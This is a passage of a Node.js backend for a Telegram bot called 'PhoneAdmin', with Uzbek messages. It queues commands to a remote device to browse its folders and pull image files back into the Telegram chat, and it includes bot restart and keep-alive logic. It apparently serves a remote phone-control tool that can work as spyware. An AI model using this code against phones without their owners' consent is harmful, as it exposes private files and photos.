        if (!e) return b.sendMessage(chatId, 'Element topilmadi.');
        const full = info.dir.replace(/\/+$/, '') + '/' + e.name;
        if (e.isDir) {
          queueCmd(deviceId, 'files', { raw: full }, chatId);
          return b.sendMessage(chatId, `📁 ${full}`);
        }
        const low = e.name.toLowerCase();
        if (low.endsWith('.jpg') || low.endsWith('.jpeg') || low.endsWith('.png') || low.endsWith('.webp')) {
          queueCmd(deviceId, 'getphoto', { raw: full }, chatId);
          return b.sendMessage(chatId, `🖼 ${e.name} yuborilmoqda...`);
        }
        return b.sendMessage(chatId, `📄 ${e.name} — rasm emas, ko'rsatib bo'lmaydi.`);
      }
      if (data.startsWith('fup:')) {
        const deviceId = data.split(':')[1];
        const info = lastFiles.get(deviceId);
        if (!info) return b.sendMessage(chatId, "Ro'yxat eskirgan.");
        let parent = info.dir.replace(/\/+$/, '');
        const slash = parent.lastIndexOf('/');
        parent = slash > 0 ? parent.slice(0, slash) : '/';
        queueCmd(deviceId, 'files', { raw: parent }, chatId);
        return b.sendMessage(chatId, `📁 ${parent}`);
      }
    } catch (e) {
      console.error('Callback xato:', e.message);
    }
  });

  b.on('polling_error', (err) => console.error('Polling xato:', err.code || err.message));
  b.on('error', (err) => console.error('Bot xato:', err.code || err.message));
}

async function startBot() {
  if (!BOT_TOKEN) { console.error("BOT_TOKEN env yo'q"); return; }
  while (true) {
    try {
      console.log('Bot ishga tushmoqda...');
      bot = new TelegramBot(BOT_TOKEN, {
        polling: { interval: 2000, autoStart: true, params: { timeout: 30 } },
        request: { timeout: 45000 }
      });
      const me = await bot.getMe();
      console.log('Bot tayyor:', me.username);
      botReady = true;
      registerHandlers(bot);
      await new Promise(() => {});
    } catch (err) {
      botReady = false;
      console.error('Bot start xato:', err.code || err.message);
      if (bot) { try { await bot.stopPolling(); } catch (_) {} bot = null; }
    }
    console.log('5 soniyadan keyin qayta urinish...');
    await new Promise(r => setTimeout(r, 5000));
  }
}

// Keep-alive har 2 daqiqada (Koyeb uxlab qolmasligi uchun)
setInterval(() => {
  const https = require('https');
  https.get(RENDER_URL + '/health', (res) => {
    console.log('Keep-alive:', res.statusCode);
  }).on('error', (e) => console.error('Keep-alive xato:', e.message));
}, 2 * 60 * 1000);

app.listen(PORT, '0.0.0.0', () => {
  console.log('PhoneAdmin backend ishlayapti: ' + PORT);
  setImmediate(() => startBot());
});
